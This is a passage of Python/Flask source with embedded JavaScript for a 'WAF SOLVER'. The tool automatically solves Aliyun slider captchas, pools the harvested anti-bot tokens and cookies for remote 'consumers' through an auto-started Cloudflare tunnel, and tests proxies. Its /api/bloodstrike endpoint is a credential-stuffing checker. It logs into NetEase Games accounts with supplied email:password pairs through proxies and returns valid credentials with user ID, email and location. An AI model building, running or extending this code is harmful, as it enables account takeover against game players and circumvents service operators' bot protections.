            parent.postMessage({type:'log',msg:'Slider hidden — accepted','cls':'sok'},'*');
            done=true;break;
          }
        }
        if(_hasCookie('acw_sc__v2')||_hasCookie('acw_tc')){
          parent.postMessage({type:'log',msg:'acw_ cookie detected — accepted','cls':'sok'},'*');
          verified=true;done=true;break;
        }
      }

      if(done){
        if(verified) parent.postMessage({type:'log',msg:'Verified! Waiting SDK callback...', cls:'sok'},'*');
        await sleep(400);
        return;
      }

      if(att<4){
        parent.postMessage({type:'log',msg:'Retry ('+(att+2)+'/5)...', cls:'swn'},'*');
        clickRetry();
        await sleep(500);
        let ok2=false;
        for(let j=0;j<10;j++){
          if(document.querySelector('#aliyunCaptcha-sliding-slider')){ok2=true;break;}
          await sleep(200);
        }
        if(!ok2) break;
      }
    }
    parent.postMessage({type:'failed',reason:'ms_slider'},'*');
  }

  if(document.readyState==='complete') setTimeout(solve,200);
  else window.addEventListener('load',()=>setTimeout(solve,200));
})();
<\/script>`;

  async function solveLoop(){
    while(true){
      if(myOk > 0 && (myOk % RESET_EVERY) === 0 && !isResetting){
        await hardReset('cycle ' + myOk + '/' + RESET_EVERY);
        return;
      }
      if(consecutiveFails >= STREAK_LIMIT && !isResetting){
        await hardReset(STREAK_LIMIT + '-fail streak');
        return;
      }

      setState('FETCHING...','swn');
      let waf;
      try{
        const r = await fetch('/api/waf');
        const rawText = await r.text();
        try{
          waf = JSON.parse(rawText);
          // Clean parse — reset the interstitial streak counter.
          consecutiveInterstitials = 0;
        }catch(je){
          // Server returned non-JSON (HTML WAF interstitial or error page).
          // This is transient — do NOT count against consecutiveFails.
          consecutiveInterstitials++;
          // Exponential backoff: 2s, 4s, 8s, 16s, then hard-reset.
          if(consecutiveInterstitials >= INTERSTITIAL_LIMIT){
            slog('WAF non-JSON x'+consecutiveInterstitials+' — reloading frame','sfl');
            await hardReset('interstitial-storm x'+consecutiveInterstitials);
            return;
          }
          const backoff = Math.min(16000, 1000 * Math.pow(2, consecutiveInterstitials));
          slog('WAF returned non-JSON (interstitial?) x'+consecutiveInterstitials+' — retrying in '+(backoff/1000).toFixed(0)+'s','swn');
          await sleep(backoff);
          continue;
        }
      }catch(e){
        slog('Fetch error: '+e.message,'sfl');
        consecutiveFails++;
        await sleep(1000);
        continue;
      }
      if(!waf.ok){
        if(waf.error === 'cycle_reset'){
          await hardReset('backend cycle_reset');
          return;
        }
        if(waf.error === 'no_pending'){
          setState('WAITING...','swn');
          await sleep(2000);
          continue;
        }
        slog('WAF error: '+(waf.error||'unknown')+' - '+(waf.detail||''),'sfl');
        consecutiveFails++;
        await sleep(1000);
        continue;
      }

      if(waf.cycle_count !== undefined && waf.cycle_every){
        $cycle.textContent = (waf.cycle_count % waf.cycle_every) + '/' + waf.cycle_every;
      }

      const sessId = waf.sid || '???';
      slog('Session: '+sessId.slice(0,12)+'… pending='+(waf.pending_id?waf.pending_id.slice(0,8)+'…':'none'),'sinf');

      setState('SOLVING...','swn');
      const result = await injectAndSolve(waf);

      if(result && result.type === 'solved'){
        myOk++;
        consecutiveFails = 0;
        consecutiveInterstitials = 0;
        $ok.textContent = myOk;
        const cycleNow = (myOk % RESET_EVERY);
        $cycle.textContent = cycleNow + '/' + RESET_EVERY;
        slog('SOLVED #'+myOk+' (cycle '+cycleNow+'/'+RESET_EVERY+') - asig='+result.u_asig.slice(0,20)+'...','sok');

        const payload = {
          u_atoken: result.u_atoken || '',
          u_asig:   result.u_asig || '',
          cookies:  {...(waf.cookies || {}), ...(result.cookies || {})},
          ts:       result.ts,
          full_url: result.full_url || '',
          sid:      waf.sid || '',
          pending_id: result.pending_id || waf.pending_id || '',
        };
        fetch('/api/token',{method:'POST',headers:{'Content-Type':'application/json'},
          body:JSON.stringify(payload)}).catch(()=>{});

        setState('SOLVED','sok');
        await sleep(100);

        if(myOk % RESET_EVERY === 0){
          await hardReset('cycle done ' + myOk);
          return;
        }
        continue;
      } else {
        myFail++;
        consecutiveFails++;
        $fl.textContent = myFail;
        slog('Failed: '+(result?.reason||'timeout')+' (streak='+consecutiveFails+'/'+STREAK_LIMIT+')','sfl');
        fetch('/api/fail',{method:'POST'}).catch(()=>{});
        setState('FAILED','sfl');
        await sleep(300);
      }
    }
  }

  function injectAndSolve(waf){
    return new Promise(resolve => {
      const container = document.getElementById('waf-container');
      container.innerHTML = '';
      const iframe = document.createElement('iframe');
      iframe.style.cssText = 'width:100%;height:100%;border:none';
      container.appendChild(iframe);
      for(const [name,value] of Object.entries(waf.cookies||{})){
        document.cookie = name+'='+value+'; path=/; SameSite=Lax';
      }
      let done = false;
      const finish = (data) => {
        if(done) return;
        done = true;
        window.removeEventListener('message', onMsg);
        clearTimeout(timer);
        resolve(data);
      };
      const onMsg = (e) => {
        if(!e.data || !e.data.type) return;
        switch(e.data.type){
          case 'solved': finish(e.data); break;
          case 'failed': finish({type:'failed', reason: e.data.reason||'solve_failed'}); break;
          case 'log':    slog(e.data.msg, e.data.cls||'sinf'); break;
        }
      };
      window.addEventListener('message', onMsg);
      const timer = setTimeout(()=>{
        slog('Timeout 60s — slider not solved in time','sfl');
        finish({type:'failed', reason:'timeout'});
      }, 60000);
      try{
        const doc = iframe.contentDocument || iframe.contentWindow.document;
        let script = SOLVE_JS.replace(/__WAFSID__/g, waf.sid || '').replace(/__PENDINGID__/g, waf.pending_id || '').replace(/__PORT__/g, LOCAL_PORT);
        doc.open();
        doc.write(script + waf.html);
        doc.close();
      }catch(e){
        slog('Iframe write error: '+e.message,'sfl');
        finish({type:'failed', reason:'iframe_error'});
      }
    });
  }

  fetch('/api/status').then(r=>r.json()).then(j=>{
    if(j && j.solve_reset_every) RESET_EVERY = j.solve_reset_every;
    if(j && j.cycle_every) $cycle.textContent = '0/' + j.cycle_every;
    if(j && j.port) LOCAL_PORT = String(j.port);
    slog('Solver ready - cycle ' + RESET_EVERY + ', streak ' + STREAK_LIMIT + ', auto reload','sok');
  }).catch(()=>{
    slog('Solver ready - cycle ' + RESET_EVERY + ', streak ' + STREAK_LIMIT,'sok');
  });
  solveLoop();
})();
</script>
</body></html>
"""

# * MONITOR HTML *
MONITOR_HTML = """<!DOCTYPE html><html><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Monitor</title>
<style>
:root{
  --paper:#0d0f12; --panel:#131619; --line:#242a30; --line-soft:#1b2025;
  --ink:#e8edf2; --ink-2:#98a4b0; --ink-3:#8b96a3;
  --pass:#3ddc84; --fail:#ff5a5f; --live:#ffc247; --info:#6aa9ff;
  --mono:ui-monospace,'Cascadia Mono',Consolas,'SF Mono',Menlo,monospace;
  --sans:'Inter var',Inter,'Segoe UI',system-ui,-apple-system,sans-serif;
}
*{margin:0;padding:0;box-sizing:border-box}
body{
  background:var(--paper);color:var(--ink);
  font:13px/1.5 var(--sans);
  padding:18px 20px 28px;
  -webkit-font-smoothing:antialiased;
  font-variant-numeric:tabular-nums;
  max-width:1400px;margin:0 auto;
}
h1{display:flex;align-items:center;gap:9px;font-size:15px;font-weight:600;
  letter-spacing:-.01em;color:var(--ink);padding-bottom:14px;margin-bottom:16px;
  border-bottom:1px solid var(--line);}
h1 .dot{width:6px;height:6px;border-radius:50%;background:var(--pass);
  box-shadow:0 0 0 3px rgba(61,220,132,.12);animation:pulse 2.4s ease-in-out infinite;}
@keyframes pulse{0%,100%{opacity:1}50%{opacity:.35}}
h1 .sub{margin-left:auto;font-family:var(--mono);font-size:11px;font-weight:400;
  color:var(--ink-3);letter-spacing:0;}
.stats{display:grid;grid-template-columns:repeat(6,1fr);border:1px solid var(--line);
  border-radius:8px;overflow:hidden;margin-bottom:16px;background:var(--panel);}
.s{padding:13px 15px;border-right:1px solid var(--line-soft);background:var(--panel);
  transition:background .16s ease;}
.s:last-child{border-right:none}
.s:hover{background:#171b1f}
.s .n{font-family:var(--mono);font-size:21px;font-weight:600;letter-spacing:-.02em;
  line-height:1.15;margin-bottom:3px;color:var(--ink);}
.s .l{font-size:9.5px;color:var(--ink-3);text-transform:uppercase;letter-spacing:.09em;}
.s.ok .n{color:var(--pass)} .s.fl .n{color:var(--fail)} .s.pl .n{color:var(--live)}
.s.rt .n{color:var(--info)} .s.sr .n{color:var(--ink)} .s.us .n{color:var(--ink-2)}
.row{display:grid;grid-template-columns:1.15fr 1fr;gap:14px;margin-bottom:14px}
.row>div{min-width:0}
h3{font-size:9.5px;color:var(--ink-3);text-transform:uppercase;letter-spacing:.1em;
  margin-bottom:7px;font-weight:600;}
.box{background:var(--panel);border:1px solid var(--line);border-radius:8px;overflow:hidden;}
.log{height:240px;overflow-y:auto;padding:9px 12px;
  font-family:var(--mono);font-size:11.5px;line-height:1.75;
  scrollbar-width:thin;scrollbar-color:var(--line) transparent;}
.log::-webkit-scrollbar{width:6px}
.log::-webkit-scrollbar-thumb{background:var(--line);border-radius:3px}
.log>div{display:flex;gap:9px;padding:1px 0;animation:fadein .18s ease-out}
@keyframes fadein{from{opacity:0;transform:translateY(1px)}to{opacity:1;transform:none}}
.log .ok{color:var(--pass)} .log .fl{color:var(--fail)}
.log .ts{color:var(--ink-3);flex-shrink:0}
table{width:100%;border-collapse:collapse;font-size:11.5px}
th{color:var(--ink-3);font-size:9.5px;text-transform:uppercase;letter-spacing:.09em;
  padding:9px 12px;text-align:left;border-bottom:1px solid var(--line);
  font-weight:600;background:var(--panel);position:sticky;top:0;}
td{padding:7px 12px;border-bottom:1px solid var(--line-soft);color:var(--ink-2)}
tr:last-child td{border-bottom:none}
tbody tr{transition:background .12s ease}
tbody tr:hover{background:#171b1f}
.mono{font-family:var(--mono);font-size:11px;color:var(--ink)}
.tag{display:inline-block;padding:1px 7px;border-radius:3px;font-size:9.5px;
  font-weight:600;letter-spacing:.03em;border:1px solid transparent;}
.tag-g{background:rgba(61,220,132,.1);color:var(--pass);border-color:rgba(61,220,132,.22)}
.tag-r{background:rgba(255,90,95,.1);color:var(--fail);border-color:rgba(255,90,95,.22)}
.tag-b{background:rgba(106,169,255,.1);color:var(--info);border-color:rgba(106,169,255,.22)}
.bar{height:2px;background:#222830;border-radius:2px;margin-top:5px;overflow:hidden}
.bar>div{height:100%;border-radius:2px;transition:width .3s ease}
.empty{text-align:center;padding:22px;color:var(--ink-3);font-size:11px;font-family:var(--mono)}
a:focus-visible,button:focus-visible,[tabindex]:focus-visible{outline:2px solid var(--info);outline-offset:2px}
.foot{display:grid;grid-template-columns:repeat(4,1fr);border:1px solid var(--line);
  border-radius:8px;overflow:hidden;margin-top:4px;background:var(--panel);}
.foot>div{padding:12px;text-align:center;border-right:1px solid var(--line-soft)}
.foot>div:last-child{border-right:none}
.foot .fv{font-family:var(--mono);font-size:16px;font-weight:600;color:var(--ink)}
.foot .fl2{font-size:9.5px;color:var(--ink-3);margin-top:3px;text-transform:uppercase;letter-spacing:.09em;}
@media (max-width:1000px){
  .stats{grid-template-columns:repeat(3,1fr)}
  .s:nth-child(3n){border-right:none}
  .s:nth-child(-n+3){border-bottom:1px solid var(--line-soft)}
  .row{grid-template-columns:1fr}
}
@media (max-width:620px){
  body{padding:12px}
  .stats{grid-template-columns:repeat(2,1fr)}
  .s:nth-child(3n){border-right:1px solid var(--line-soft)}
  .s:nth-child(2n){border-right:none}
  .s:nth-child(-n+4){border-bottom:1px solid var(--line-soft)}
  .foot{grid-template-columns:repeat(2,1fr)}
  .foot>div:nth-child(2n){border-right:none}
  .foot>div:nth-child(-n+2){border-bottom:1px solid var(--line-soft)}
  .log{height:200px}
}
@media (prefers-reduced-motion:reduce){
  h1 .dot{animation:none} .log>div{animation:none}
  *{transition-duration:.01ms!important}
}
</style></head><body>

<h1><span class="dot"></span>Solver Monitor<span class="sub" id="hdr">connecting</span></h1>

<div class="stats">
  <div class="s ok"><div class="n" id="ok">0</div><div class="l">Solved</div></div>
  <div class="s fl"><div class="n" id="fl">0</div><div class="l">Failed</div></div>
  <div class="s pl"><div class="n" id="pl">0</div><div class="l">Pool</div></div>
  <div class="s rt"><div class="n" id="rt">0</div><div class="l">Rate / min</div></div>
  <div class="s sr"><div class="n" id="sr">0%</div><div class="l">Success</div></div>
  <div class="s us"><div class="n" id="us">0</div><div class="l">Consumers</div></div>
</div>

<div class="row">
  <div><h3>Event log</h3><div class="box"><div class="log" id="lg"></div></div></div>
  <div><h3>Consumers</h3><div class="box" style="max-height:240px;overflow-y:auto">
    <table><thead><tr><th>IP</th><th>Count</th><th>Last</th></tr></thead><tbody id="ct"></tbody></table>
    <div class="empty" id="ct-e">no consumers</div></div></div>
</div>

<div class="row">
  <div><h3>Token pool (""" + str(TOKEN_EXPIRY) + """s TTL)</h3><div class="box" style="max-height:190px;overflow-y:auto">
    <table><thead><tr><th>Token</th><th>Age</th><th>TTL</th><th></th></tr></thead><tbody id="pa"></tbody></table>
    <div class="empty" id="pa-e">pool empty</div></div></div>
  <div><h3>Recent tokens</h3><div class="box" style="max-height:190px;overflow-y:auto">
    <table><thead><tr><th>#</th><th>atoken</th><th>asig</th></tr></thead><tbody id="tk"></tbody></table>
    <div class="empty" id="tk-e">none yet</div></div></div>
</div>

<div class="foot">
  <div><div class="fv" id="tc">0</div><div class="fl2">Consumed</div></div>
  <div><div class="fv" id="tu">0</div><div class="fl2">Used</div></div>
  <div><div class="fv" id="te">120s</div><div class="fl2">Expiry</div></div>
  <div><div class="fv" id="up">0s</div><div class="fl2">Uptime</div></div>
</div>

<script>
function fmt(s){if(s<60)return s+'s';if(s<3600)return~~(s/60)+'m';return~~(s/3600)+'h '+~~(s%3600/60)+'m';}
async function poll(){try{
  const r=await fetch('/api/monitor?key=""" + MONITOR_KEY + """'),d=await r.json();
  document.getElementById('ok').textContent=d.solved;
  document.getElementById('fl').textContent=d.failed;
  document.getElementById('pl').textContent=d.pool;
  document.getElementById('rt').textContent=d.rate;
  document.getElementById('sr').textContent=d.success_rate+'%';
  document.getElementById('us').textContent=d.unique_consumers||0;
  document.getElementById('tc').textContent=d.total_consumed||0;
  document.getElementById('tu').textContent=d.used||0;
  document.getElementById('te').textContent=(d.token_expiry||120)+'s';
  document.getElementById('up').textContent=fmt(d.uptime);
  const h=document.getElementById('hdr');
  if(h) h.textContent='live \\u00b7 '+fmt(d.uptime)+' up';
  document.getElementById('lg').innerHTML=(d.log||[]).map(function(e){
    return '<div class="'+(e.ok?'ok':'fl')+'"><span class="ts">'+e.ts+'</span><span>'+e.msg+'</span></div>';
  }).join('');
  document.getElementById('lg').scrollTop=9e9;
  const ct=document.getElementById('ct'),cte=document.getElementById('ct-e');
  if(d.consumers&&d.consumers.length){cte.style.display='none';ct.innerHTML=d.consumers.map(function(c){
    return '<tr><td class="mono">'+c.ip+'</td><td><span class="tag tag-b">'+c.count+'</span></td><td>'+(c.last===0?'now':c.last+'s')+'</td></tr>';
  }).join('');}else{cte.style.display='';ct.innerHTML='';}
  const pa=document.getElementById('pa'),pae=document.getElementById('pa-e');
  if(d.pool_ages&&d.pool_ages.length){pae.style.display='none';pa.innerHTML=d.pool_ages.map(function(p){
    const pct=Math.max(0,Math.min(100,p.remaining/(d.token_expiry||120)*100));
    const cl=pct>50?'var(--pass)':pct>20?'var(--live)':'var(--fail)';
    return '<tr><td class="mono">'+p.asig+'</td><td>'+p.age+'s</td><td>'+p.remaining+'s<div class="bar"><div style="width:'+pct+'%;background:'+cl+'"></div></div></td><td>'+(p.remaining>0?'<span class="tag tag-g">ok</span>':'<span class="tag tag-r">exp</span>')+'</td></tr>';
  }).join('');}else{pae.style.display='';pa.innerHTML='';}
  const tk=document.getElementById('tk'),tke=document.getElementById('tk-e');
  if(d.recent&&d.recent.length){tke.style.display='none';tk.innerHTML=d.recent.map(function(t,i){
    return '<tr><td>'+(i+1)+'</td><td class="mono">'+(t.u_atoken||'').slice(0,14)+'</td><td class="mono">'+(t.u_asig||'').slice(0,18)+'</td></tr>';
  }).join('');}else{tke.style.display='';tk.innerHTML='';}
  document.title='S:'+d.solved+' P:'+d.pool;
}catch(e){}
}
setInterval(poll,1500);poll();
</script></body></html>"""

# * Cloudflare Tunnel *
import atexit as _atexit, platform as _platform, sys as _sys

_cf_process = None

def _setup_cloudflared(port: int):
    global _cf_process
    cf_bin = shutil.which('cloudflared')
    os_name = _sys.platform
    machine = _platform.machine().lower()
    if machine in ('x86_64', 'amd64', 'x86'):
        arch = 'amd64'
    elif machine in ('aarch64', 'arm64'):
        arch = 'arm64'
    else:
        arch = 'amd64'

    if cf_bin:
        print(f"  \033[92m* cloudflared ditemukan: {cf_bin}\033[0m", flush=True)
    else:
        print("  \033[93m* cloudflared belum terinstall, auto-installing...\033[0m", flush=True)
        if os_name == 'win32':
            if arch == 'arm64':
                print("  \033[91m* Windows ARM belum didukung cloudflared\033[0m", flush=True)
                return
            url = "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-windows-amd64.exe"
            dest_dir = os.path.join(os.path.expanduser('~'), '.local', 'bin')
            dest = os.path.join(dest_dir, 'cloudflared.exe')
        elif os_name == 'darwin':
            url = f"https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-darwin-{arch}.tgz"
            dest_dir = os.path.join(os.path.expanduser('~'), '.local', 'bin')
            dest = os.path.join(dest_dir, 'cloudflared')
        else:
            url = f"https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-{arch}"
            dest_dir = os.path.join(os.path.expanduser('~'), '.local', 'bin')
            dest = os.path.join(dest_dir, 'cloudflared')
        os.makedirs(dest_dir, exist_ok=True)
        print(f"  *  Downloading cloudflared dari {url} ...", flush=True)
        try:
            if os_name == 'darwin':
                tgz_path = os.path.join(dest_dir, 'cloudflared.tgz')
                _dl_ok = False
                for dl_cmd in [['curl','-fSL','-o',tgz_path,url],['wget','-q','-O',tgz_path,url]]:
                    try:
                        dl = subprocess.run(dl_cmd, capture_output=True, text=True, timeout=120)
                        if dl.returncode == 0:
                            _dl_ok = True
                            break
                    except FileNotFoundError:
                        continue
                if not _dl_ok:
                    print(f"  \033[91m* Download gagal\033[0m", flush=True)
                    return
                import tarfile
                with tarfile.open(tgz_path, 'r:gz') as tf:
                    tf.extract('cloudflared', dest_dir)
                os.remove(tgz_path)
                os.chmod(dest, 0o755)
            else:
                # Robust download: urllib with certifi + curl/wget fallback.
                _dl_ok = False
                try:
                    import urllib.request, ssl
                    ctx_ssl = ssl.create_default_context()
                    try:
                        import certifi
                        ctx_ssl = ssl.create_default_context(cafile=certifi.where())
                    except Exception:
                        pass
                    req = urllib.request.Request(url, headers={"User-Agent": "cloudflared-installer/1.0"})
                    with urllib.request.urlopen(req, timeout=120, context=ctx_ssl) as resp:
                        with open(dest, 'wb') as fh:
                            shutil.copyfileobj(resp, fh)
                    _dl_ok = os.path.getsize(dest) > 1000
                except Exception as e:
                    print(f"  \033[93m* urllib download failed: {e}, trying curl/wget...\033[0m", flush=True)
                if not _dl_ok:
                    for dl_cmd in [['curl','-fSL','-o',dest,url],['wget','-q','-O',dest,url]]:
                        try:
                            dl = subprocess.run(dl_cmd, capture_output=True, text=True, timeout=120)
                            if dl.returncode == 0 and os.path.exists(dest) and os.path.getsize(dest) > 1000:
                                _dl_ok = True
                                break
                        except FileNotFoundError:
                            continue
                if not _dl_ok:
                    print(f"  \033[91m* Download gagal\033[0m", flush=True)
                    return
                if os_name != 'win32':
                    os.chmod(dest, 0o755)
            cf_bin = dest
            if dest_dir not in os.environ.get('PATH', ''):
                os.environ['PATH'] = dest_dir + os.pathsep + os.environ.get('PATH', '')
            print(f"  \033[92m* cloudflared terinstall: {dest}\033[0m", flush=True)
        except Exception as e:
            print(f"  \033[91m* Install cloudflared gagal: {e}\033[0m", flush=True)
            return

    cmd = [cf_bin, 'tunnel', '--url', f'http://localhost:{port}']
    print(f"  \033[96m* Menjalankan: {' '.join(cmd)}\033[0m", flush=True)
    popen_kwargs = dict(stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                        encoding='utf-8', errors='replace')
    if os_name == 'win32':
        popen_kwargs['creationflags'] = subprocess.CREATE_NO_WINDOW
    try:
        _cf_process = subprocess.Popen(cmd, **popen_kwargs)
    except Exception as e:
        print(f"  \033[91m* Gagal start cloudflared: {e}\033[0m", flush=True)
        return
    _tunnel_found = threading.Event()
    def _read_stream(stream, label):
        try:
            for line in iter(stream.readline, ''):
                line = line.strip()
                if not line:
                    continue
                m = re.search(r'(https://[a-zA-Z0-9\-]+\.trycloudflare\.com)', line)
                if m and not _tunnel_found.is_set():
                    _tunnel_found.set()
                    tunnel_url = m.group(1)
                    print(f"\n  \033[92m{'='*52}\033[0m", flush=True)
                    print(f"  \033[92m* CLOUDFLARE TUNNEL AKTIF\033[0m", flush=True)
                    print(f"  \033[92m   {tunnel_url}\033[0m", flush=True)
                    print(f"  \033[92m{'='*52}\033[0m\n", flush=True)
        except Exception as e:
            print(f"  \033[93m* cloudflared {label} reader error: {e}\033[0m", flush=True)
    for stream, label in [(_cf_process.stdout, 'stdout'), (_cf_process.stderr, 'stderr')]:
        t = threading.Thread(target=_read_stream, args=(stream, label), daemon=True)
        t.start()
    print("  \033[96m* Menunggu tunnel URL (max 20s)...\033[0m", flush=True)
    if not _tunnel_found.wait(timeout=20):
        print("  \033[93m* Tunnel URL belum muncul dalam 20s\033[0m", flush=True)
    def _kill_cf():
        if _cf_process and _cf_process.poll() is None:
            print("\n  \033[93m*  Menutup cloudflared tunnel...\033[0m", flush=True)
            _cf_process.terminate()
            try:
                _cf_process.wait(timeout=5)
            except subprocess.TimeoutExpired:
                _cf_process.kill()
    _atexit.register(_kill_cf)

# Legacy stubs — the browser-backed path never emits COMPUTE.
_cache_lock = threading.Lock()
_HARNESS_CHECKED = False

def _extract_compute(html, sess, tmp, ua):
    """Legacy stub — the browser-backed fetch path never triggers COMPUTE."""
    return False

def _run_harness_v2(tmp, ua, lang="en-US,en;q=0.9", tag=""):
    """Legacy stub — the browser-backed fetch path never triggers COMPUTE."""
    return None, "harness_disabled (browser-backed fetch is in use)"


@app.route('/api/bloodstrike', methods=['POST'])
def api_bloodstrike():
    """NetEase / BloodStrike email:pass check + info wire. Uses user proxy when given."""
    d = request.get_json(force=True, silent=True) or {}
    account = str(d.get('account') or d.get('email') or d.get('user') or '').strip()
    password = str(d.get('password') or d.get('pass') or '').strip()
    proxy = (d.get('proxy') or '').strip() or None
    if not account or not password:
        return jsonify({'ok': False, 'error': 'need_account', 'reason': 'account + password required'}), 400
    print(f"  [api/bloodstrike] {account} proxy={'yes' if proxy else 'no'}", flush=True)
    try:
        from curl_cffi import requests as crq
    except Exception as e:
        return jsonify({'ok': False, 'error': 'no_curl_cffi', 'reason': str(e)}), 500
    import hashlib as _hl
    import urllib.parse as _up
    LOGIN_URL = "https://account.neteasegames.com/oauth/v2/email/login?lang=en_US"
    INFO_URL = "https://account.neteasegames.com/ucenter/user/info?lang=en_US"
    REDIRECT = "https://account.neteasegames.com/account/home?lang=en_US"
    hdrs = {
        "Host": "account.neteasegames.com",
        "Accept": "application/json, text/plain, */*",
        "User-Agent": "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
        "Content-Type": "application/x-www-form-urlencoded",
        "Origin": "https://account.neteasegames.com",
        "Referer": "https://account.neteasegames.com/account/login?client_id=official",
    }
    body = _up.urlencode({
        "account": account,
        "hash_password": _hl.md5(password.encode("utf-8")).hexdigest(),
        "agreement_ids": "",
        "client_id": "official",
        "response_type": "cookie",
        "redirect_uri": REDIRECT,
        "state": "official_state",
    })
    proxies = None
    if proxy:
        px = proxy
        if not px.startswith(("http://", "https://", "socks5://", "socks4://")):
            # try normalize host:port:user:pass or user:pass@host:port
            if "@" in px:
                px = "http://" + px
            else:
                parts = px.split(":")
                if len(parts) == 2:
                    px = f"http://{parts[0]}:{parts[1]}"
                elif len(parts) == 4 and parts[1].isdigit():
                    px = f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
                elif len(parts) == 4 and parts[3].isdigit():
                    px = f"http://{parts[0]}:{parts[1]}@{parts[2]}:{parts[3]}"
                else:
                    px = "http://" + px
        proxies = {"http": px, "https": px}
    s = crq.Session(impersonate="chrome120")
    if proxies:
        s.proxies = proxies
    try:
        r = s.post(LOGIN_URL, headers=hdrs, data=body, timeout=45, allow_redirects=False)
    except Exception as e:
        return jsonify({'ok': False, 'status': 'network', 'error': 'network', 'reason': str(e)[:200]}), 200
    if r.status_code == 429:
        return jsonify({'ok': False, 'status': 'rate', 'error': 'rate', 'reason': 'http_429'}), 200
    if r.status_code != 200:
        return jsonify({'ok': False, 'status': 'error', 'error': 'http', 'reason': f'http_{r.status_code}'}), 200
    try:
        data = r.json()
    except Exception:
        return jsonify({'ok': False, 'status': 'error', 'error': 'bad_json', 'reason': (r.text or '')[:120]}), 200
    code = data.get('code', -999)
    msg = data.get('msg') or data.get('message') or data.get('error') or ''
    if code != 0:
        ml = (msg or '').lower()
        st = 'invalid'
        if any(t in ml for t in ('too many', 'rate', 'try later', 'frequent')):
            st = 'rate'
        elif any(t in ml for t in ('captcha', 'verify', 'human')):
            st = 'captcha'
        return jsonify({'ok': False, 'status': st, 'code': code, 'reason': msg or f'code_{code}'}), 200
    info = {}
    try:
        ir = s.get(INFO_URL, headers=hdrs, timeout=30)
        if ir.status_code == 200:
            ij = ir.json()
            if ij.get('code') == 0:
                u = ij.get('user') or {}
                info = {
                    'uid': u.get('user_id'),
                    'username': u.get('account_name'),
                    'email': u.get('user_email'),
                    'location': u.get('location'),
                }
    except Exception:
        pass
    return jsonify({
        'ok': True, 'status': 'valid',
        'account': account, 'password': password,
        'info': info,
        'uid': info.get('uid'),
        'username': info.get('username'),
        'email': info.get('email'),
        'location': info.get('location'),
    })


@app.route('/api/proxy_test', methods=['POST'])
def api_proxy_test():
    """Test a proxy against a target URL/API. Returns status + latency."""
    d = request.get_json(force=True, silent=True) or {}
    proxy = (d.get('proxy') or '').strip()
    url = (d.get('url') or d.get('target') or 'https://httpbin.org/ip').strip()
    if not proxy:
        return jsonify({'ok': False, 'error': 'need_proxy', 'reason': 'proxy required'}), 400
    if not url.startswith('http'):
        url = 'https://' + url
    print(f"  [api/proxy_test] {proxy[:40]} -> {url[:60]}", flush=True)
    px = proxy
    if not px.startswith(("http://", "https://", "socks5://", "socks4://")):
        if "@" in px:
            px = "http://" + px
        else:
            parts = px.split(":")
            if len(parts) == 2:
                px = f"http://{parts[0]}:{parts[1]}"
            elif len(parts) == 4 and parts[1].isdigit():
                px = f"http://{parts[2]}:{parts[3]}@{parts[0]}:{parts[1]}"
            elif len(parts) == 4 and parts[3].isdigit():
                px = f"http://{parts[0]}:{parts[1]}@{parts[2]}:{parts[3]}"
            else:
                px = "http://" + px
    try:
        from curl_cffi import requests as crq
        import time as _t
        t0 = _t.time()
        r = crq.get(url, proxies={"http": px, "https": px}, timeout=30, impersonate="chrome120")
        ms = int((_t.time() - t0) * 1000)
        body = (r.text or '')[:300]
        return jsonify({
            'ok': True, 'status_code': r.status_code, 'latency_ms': ms,
            'proxy': px, 'url': url, 'body_preview': body,
            'reason': f'OK · HTTP {r.status_code} · {ms}ms',
        })
    except Exception as e:
        return jsonify({
            'ok': False, 'error': 'proxy_fail', 'reason': str(e)[:250],
            'proxy': px, 'url': url,
        }), 200


if __name__ == '__main__':
    import argparse
    ap = argparse.ArgumentParser()
    ap.add_argument('--port', type=int, default=int(os.getenv('HOST_PORT') or os.getenv('WAF_PORT') or 5555))
    ap.add_argument('--host', default='127.0.0.1')
    ap.add_argument('--proxies', default='proxies.txt')
    ap.add_argument('--tokens', default=None)
    ap.add_argument('--no-tunnel', action='store_true')
    ap.add_argument('--warm-pages', type=int, default=None)
    ap.add_argument('--solve-timeout', type=int, default=None)
    args = ap.parse_args()
    PORT = args.port
    os.environ['WAF_PORT'] = str(PORT)

    if args.warm_pages is not None:
        WARM_SIZE = max(1, int(args.warm_pages))
        os.environ['WAF_WARM_PAGES'] = str(WARM_SIZE)
    if args.solve_timeout is not None:
        WAF_FETCH_TIMEOUT_S = max(5, int(args.solve_timeout))
        os.environ['WAF_SOLVE_TIMEOUT'] = str(WAF_FETCH_TIMEOUT_S)

    script_dir = os.path.dirname(os.path.abspath(__file__))
    if args.tokens:
        TOKEN_FILE = os.path.abspath(args.tokens)
    else:
        TOKEN_FILE = os.path.join(script_dir, 'tokens.txt')
    print(f"  \033[96mWAF SOLVER — browser-backed warm-pool + login proxy\033[0m")
    print(f"  \033[96mCycle: auto-reload every {CYCLE_EVERY} solves, 3-fail streak\033[0m")
    print(f"  \033[96mWarm pool: {WARM_SIZE} pages | solve timeout: {WAF_FETCH_TIMEOUT_S}s\033[0m")
    if STAGING_SLIDER_DIST > 0:
        print(f"  \033[93m* STAGING: slider fallback override = {STAGING_SLIDER_DIST}px "
              f"(env WAF_STAGING_SLIDER_DIST) — live DOM measurement still takes precedence\033[0m")
    proxy_path = args.proxies
    if not os.path.isabs(proxy_path):
        proxy_path = os.path.join(script_dir, proxy_path)
    if os.path.exists(proxy_path):
        _load_proxies(proxy_path)
    else:
        print(f"  \033[93m* No proxy file at '{proxy_path}' * running direct\033[0m", flush=True)
    print(f"  Single:  http://localhost:{args.port}/")
    print(f"  Multi:   http://localhost:{args.port}/multi?n=4")
    print(f"  Monitor: http://localhost:{args.port}/monitor?key={MONITOR_KEY}")
    print(f"  Tokens:  {TOKEN_FILE}")
    print(f"  Proxies: {len(PROXIES)} loaded")
    print(f"  Cycle:   auto reload every {CYCLE_EVERY} solves (env WAF_CYCLE_EVERY)")
    print(f"  Session: full warm recycle every {SESSION_RESET_EVERY} checks (env SESSION_RESET_EVERY)")
    print(f"  Slider:  recycle after {SLIDER_FAIL_RESET} fails (env SLIDER_FAIL_RESET)")
